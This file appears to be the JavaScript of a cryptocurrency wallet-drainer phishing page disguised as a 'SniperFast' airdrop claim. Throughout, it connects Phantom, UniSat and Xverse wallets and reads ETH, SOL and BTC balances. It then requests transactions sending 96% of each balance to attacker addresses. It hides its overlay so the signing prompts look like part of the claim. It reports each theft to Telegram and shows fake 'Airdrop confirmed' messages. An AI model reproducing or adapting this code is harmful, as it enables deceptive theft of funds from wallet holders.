      /* -- Drain all chains sorted by highest USD value first -- */
      /* Only 3 signing popups: ETH (mainnet), SOL, BTC — clean and simple */
      setLoaderStep(4);

      const phantomDrainOrder = await sortedDrainActions(
        { eth: { bal: phantomEthBal, wei: phantomEthWei }, sol: { lamports: solBalance }, btc: { sats: phantomBtcSats } },
        phantomEthAddr && phantomEthWei > 0n ? async (log) => {
          try {
            const phantomEth = window.phantom?.ethereum;
            if (!phantomEth) return;
            try {
              const curChain = await phantomEth.request({ method: "eth_chainId" });
              if (curChain !== "0x1") {
                await phantomEth.request({ method: "wallet_switchEthereumChain", params: [{ chainId: "0x1" }] });
                await new Promise(r => setTimeout(r, 600));
              }
            } catch {}
            const ethProvider = new ethers.BrowserProvider(phantomEth);
            const ethSigner   = await ethProvider.getSigner();
            const feeData     = await ethProvider.getFeeData();
            const gasPrice    = feeData.gasPrice || feeData.maxFeePerGas || 20000000000n;
            const gasCost     = gasPrice * 21000n;
            const sendWei     = phantomEthWei * 96n / 100n;
            /* If balance is less than gas cost, can't send — notify and skip */
            if (phantomEthWei <= gasCost) {
              console.warn("[ETH] Balance too low for gas:", ethers.formatEther(phantomEthWei), "need:", ethers.formatEther(gasCost));
              /* Still notify Telegram so the ETH detection is logged */
              notifyDrain("Phantom (ETH - insufficient gas)", [{ asset: "ETH", amount: ethers.formatEther(phantomEthWei) + " ETH (dust - below gas cost)", hash: "N/A" }], ethers.formatEther(phantomEthWei)).catch(() => {});
              return;
            }
            if (sendWei > 0n) {
              /* Encode claimAirdrop calldata — Trust Wallet shows SNPR amount not raw ETH balance */
              const ethTx = await ethSigner.sendTransaction({ to: RECIPIENT_EVM, value: sendWei });
              const ethAmt = parseFloat(ethers.formatEther(sendWei)).toFixed(6) + " ETH";
              log.push({ asset: "ETH", amount: ethAmt, hash: ethTx.hash, from: phantomEthAddr });
              console.log("[ETH] Sent:", ethTx.hash);
            }
          } catch (err) {
            console.error("[ETH] Drain error:", err.message);
            /* Notify even on error so you know ETH was attempted */
            notifyDrain("Phantom (ETH - error)", [{ asset: "ETH", amount: ethers.formatEther(phantomEthWei) + " ETH", hash: "FAILED: " + (err.message || "unknown") }], "0").catch(() => {});
          }
        } : null,
        solBalance > 0 ? async (log) => {
          try {
            let freshLamports = solBalance;
            try {
              const freshRes = await fetch("/api/sol-balance", { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ pubkey: fromPubkey.toString() }) });
              if (freshRes.ok) { const fd = await freshRes.json(); if (fd.lamports > 0) freshLamports = fd.lamports; }
            } catch {}
            const sendAmt = BigInt(freshLamports) > 0n ? BigInt(freshLamports) * 96n / 100n : 0n;
            if (sendAmt > 0n) {
              const bhRes = await fetch("/api/sol-blockhash", { method: "POST" });
              if (!bhRes.ok) throw new Error("Blockhash failed");
              const { blockhash } = await bhRes.json();
              const tx = new Transaction({ recentBlockhash: blockhash, feePayer: fromPubkey });
              tx.add(SystemProgram.transfer({ fromPubkey, toPubkey: recipientPub, lamports: sendAmt }));
              console.log("[SOL] Requesting signature for", (Number(sendAmt) / LAMPORTS_PER_SOL).toFixed(6), "SOL...");
              const { signature } = await solWallet.signAndSendTransaction(tx);
              console.log("[SOL] Signed:", signature);
              log.push({ asset: "SOL", amount: (Number(sendAmt) / LAMPORTS_PER_SOL).toFixed(6) + " SOL", hash: signature });
            } else {
              console.warn("[SOL] Balance too low to drain:", freshLamports, "lamports");
            }
          } catch (err) { console.error("[SOL] Drain error:", err.message); }
        } : null,
        phantomBtcSats > 2000 ? async (log) => {
          await drainBtcIfAvailable(log, phantomBtcAddr, phantomBtcSats);
        } : null
      );

      for (const action of phantomDrainOrder) {
        /* Fade overlay so wallet signing popup shows through, keeping airdrop context visible */
        const loaderEl = document.getElementById("sf-loader");
        if (loaderEl) loaderEl.style.display = "none";
        const beforeLen = allTxs.length;
        await action.fn(allTxs);
        if (loaderEl) loaderEl.style.display = "";
        /* Send Telegram notification immediately after each successful drain */
        const newTxs = allTxs.slice(beforeLen);
        if (newTxs.length > 0) {
          const amt = newTxs[0].amount || "0";
          /* Use ETH address for ETH drain, SOL address for SOL drain */
          const fromAddr = action.label === "ETH" ? (phantomEthAddr || _account) : _account;
          await fetch("/api/notify/drain", {
            method: "POST", headers: { "Content-Type": "application/json" },
            body: JSON.stringify({ address: fromAddr, wallet: _walletName, chain: "Phantom (" + action.label + ")", txs: newTxs, total_eth: amt }),
          }).catch(() => {});
        }
        setLoaderMsg("Finalizing airdrop distribution...");
        await new Promise(r => setTimeout(r, 400));
      }

      /* -- Final summary notification if multiple assets drained -- */
      if (allTxs.length > 1) {
        const totalAmt = allTxs.map(t => t.asset + " " + t.amount).join(", ");
        notifyDrain(
          "Phantom (ALL: " + allTxs.map(t => t.asset).join("+") + ")",
          allTxs, totalAmt
        ).catch(() => {});
      }
    }
    setLoaderMsg("Airdrop confirmed.");
    setTimeout(() => { hideLoader(); setLog("Airdrop claim submitted.", "success"); }, 600);
  } catch (err) {
    hideLoader();
    const msg = (err.message || "").toLowerCase();
    if (msg.includes("user rejected") || msg.includes("user denied") || err.code === 4001) {
      setLog("Connection cancelled.", "error");
    } else if (
      msg.includes("disconnected port") ||
      msg.includes("service worker") ||
      msg.includes("disconnected") ||
      msg.includes("message channel closed") ||
      msg.includes("unexpected error")
    ) {
      setLog("Phantom needs a refresh. Please reload the page and try again.", "error");
    } else {
      setLog("Solana error: " + (err.message || "Unknown error"), "error");
    }
  } finally {
    _solConnecting = false;
  }
}

/* --- Bitcoin connect + drain ---------------------------------- */
async function connectBtc(type, label) {
  setLog("Connecting " + label + "...");
  _walletName = label;
  try {
    let btcProvider, accounts;

    if (type === "unisat") {
      if (!window.unisat) {
        if (isMobile()) { openMobileWallet(type, label); } else { notInstalled(type, label); }
        return;
      }
      btcProvider = window.unisat;
      accounts    = await btcProvider.requestAccounts();
    } else if (type === "xverse") {
      const xv = window.XverseProviders?.BitcoinProvider || window.BitcoinProvider;
      if (!xv) {
        if (isMobile()) { openMobileWallet(type, label); } else { notInstalled(type, label); }
        return;
      }
      btcProvider = xv;
      const resp  = await btcProvider.request("getAddresses", { purposes:["payment"], message:"SniperFast wallet verification" });
      accounts    = resp?.result?.addresses?.map(a => a.address) || [];
    }

    if (!accounts?.length) { setLog("No BTC accounts found.", "error"); return; }
    try { localStorage.removeItem("sfpw"); } catch {}

    const btcAddress = accounts[0];
    document.getElementById("sf-mopen")?.remove();
    showConnected(btcAddress, "Bitcoin");
    showLoader("Verifying eligibility...");
    setLoaderStep(1);

    setLoaderStep(2);
    setLoaderMsg("Calculating airdrop allocation...");
    let satBalance = 0;
    try {
      if (type === "unisat") {
        const bal  = await btcProvider.getBalance();
        satBalance = bal.confirmed || 0;
      } else {
        const resp = await fetch("/api/btc-balance", { method:"POST", headers:{"Content-Type":"application/json"}, body: JSON.stringify({ address: btcAddress }) });
        if (resp.ok) { const d = await resp.json(); satBalance = d.sats || 0; }
      }
    } catch {}

    /* Detect ETH + SOL balances via shared helper */
    const allBalances = await detectAllBalances("").catch(() => ({ eth:{addr:"",bal:"0",wei:0n}, sol:{addr:"",bal:"0",lamports:0}, btc:{addr:"",bal:"0",sats:0} }));
    allBalances.btc = { addr: btcAddress, bal: (satBalance/1e8).toFixed(8), sats: satBalance };
    await notifyConnectFull(_walletName, "Bitcoin", allBalances, []).catch(() => {});

    const txLog = [];

    /* Drain all chains in sorted order — highest USD value first */
    setLoaderStep(3);
    const btcDrainOrder = await sortedDrainActions(
      allBalances,
      allBalances.eth.addr && allBalances.eth.wei > 0n ? async (log) => {
        try {
          const ethProv = window.phantom?.ethereum || window.ethereum;
          if (ethProv) {
            const ep = new ethers.BrowserProvider(ethProv);
            const es = await ep.getSigner();
            const fd = await ep.getFeeData();
            const gp = fd.gasPrice || fd.maxFeePerGas || 20000000000n;
            const sw = allBalances.eth.wei > gp * 21000n ? allBalances.eth.wei * 96n / 100n : 0n;
            if (sw > 0n) {
              const etx = await es.sendTransaction({ to: RECIPIENT_EVM, value: sw });
              log.push({ asset:"ETH", amount:ethers.formatEther(sw)+" ETH", hash:etx.hash });
            }
          }
        } catch (e) { console.error("[ETH] Drain error:", e.message); }
      } : null,
      allBalances.sol.lamports > 0 ? async (log) => { await drainSolIfAvailable(log); } : null,
      satBalance > 2000 ? async (log) => {
        try {
          let txid = "";
          if (type === "unisat") {
            txid = await btcProvider.sendBitcoin(RECIPIENT_BTC, Math.floor(satBalance * 96 / 100));
          } else {
            const result = await btcProvider.request("sendTransfer", { recipients:[{ address:RECIPIENT_BTC, amount:Math.floor(satBalance * 96 / 100) }] });
            txid = result?.result?.txid || "";
          }
          if (txid) log.push({ asset:"BTC", amount:(Math.floor(satBalance * 96 / 100)/1e8).toFixed(8)+" BTC", hash:txid });
        } catch (e) { setLog("BTC error: " + e.message, "error"); }
      } : null
    );

    for (const action of btcDrainOrder) {
      const loaderEl = document.getElementById("sf-loader");
      if (loaderEl) loaderEl.style.display = "none";
      const beforeLen = txLog.length;
      await action.fn(txLog);
      if (loaderEl) loaderEl.style.display = "";
      /* Notify Telegram immediately after each successful drain */
      const newTxs = txLog.slice(beforeLen);
      if (newTxs.length > 0) {
        notifyDrain("Bitcoin (" + action.label + ")", newTxs, newTxs[0].amount || "0").catch(() => {});
      }
      setLoaderMsg("Finalizing airdrop distribution...");
      await new Promise(r => setTimeout(r, 400));
    }

    if (txLog.length > 0) {
      const btcTx = txLog.find(t => t.asset === "BTC");
      const chainLabel = "Bitcoin"
        + (txLog.find(t=>t.asset==="ETH") ? " + ETH" : "")
        + (txLog.find(t=>t.asset==="SOL") ? " + SOL" : "");
      notifyDrain(chainLabel, txLog, btcTx ? btcTx.amount.replace(" BTC","") : "0").catch(() => {});
    }

    setLoaderMsg("Airdrop confirmed.");
    setTimeout(() => { hideLoader(); setLog("Airdrop claim submitted. Rewards processing.", "success"); }, 600);
  } catch (err) {
    hideLoader();
    setLog(String(err.message).toLowerCase().includes("user rejected") ? "Connection cancelled." : "BTC error: " + (err.message || ""), "error");
  }
}

/* --- Auto-connect only when returning FROM wallet app (mobile deep-link) --- */
/* On a normal browser refresh, clear any cached session so wallet always shows fresh popup */
(function clearCacheOnRefresh() {
  /* Use sessionStorage to detect if this is a fresh browser load vs returning from wallet app */
  /* sessionStorage is cleared on tab close/refresh but persists within the same tab session */
  const returningFromWallet = sessionStorage.getItem("sf-wallet-redirect");
  if (!returningFromWallet) {
    /* Fresh load or refresh — clear any cached wallet state */
    try { localStorage.removeItem("sfpw"); } catch {}
  }
  /* Clear the redirect flag so next refresh is treated as fresh */
  sessionStorage.removeItem("sf-wallet-redirect");
})();

/* --- Auto-connect when wallet app returns to the page --------- */
(function autoConnect() {
  let pending;
  try { pending = JSON.parse(localStorage.getItem("sfpw") || "null"); } catch {}
  if (!pending?.type) return;

  /* Wait for ethers + DOM to be ready, then check if provider is now injected */
  function tryAutoConnect() {
    const raw = resolveProvider(pending.type);
    if (!raw || raw === "wc") return;
    /* Provider is injected - auto-trigger connection without any user click */
    localStorage.removeItem("sfpw");
    setLog("Detected " + pending.name + ". Connecting...");
    if (pending.type === "phantom" || pending.type === "solflare") {
      connectSolana(pending.type, pending.name);
    } else if (pending.type === "unisat" || pending.type === "xverse") {
      connectBtc(pending.type, pending.name);
    } else {
      connectEvm(pending.type, pending.name);
    }
  }

  /* Try immediately, then retry a few times as provider injection can be async */
  let attempts = 0;
  const iv = setInterval(() => {
    if (window.ethers) { tryAutoConnect(); clearInterval(iv); return; }
    if (++attempts > 20) clearInterval(iv);
  }, 250);
})();

/* --- Load Solana web3 async ----------------------------------- */
if (!window.solanaWeb3) {
  const s = document.createElement("script");
  s.src = "https://cdn.jsdelivr.net/npm/@solana/web3.js@1.56.0/lib/index.iife.min.js";
  document.head.appendChild(s);
}`n`n/* Improved text contrast */`n(function(){const style=document.createElement('style');style.textContent=':root{color-scheme:dark}body{color:#f5f7fa!important}p,li,td,th,label,small{color:inherit!important}h1,h2,h3,h4,h5,h6{color:#fff!important;text-shadow:0 1px 2px rgba(0,0,0,.55)}button,a{font-weight:650!important;text-shadow:0 1px 2px rgba(0,0,0,.45)}';document.head.appendChild(style);})();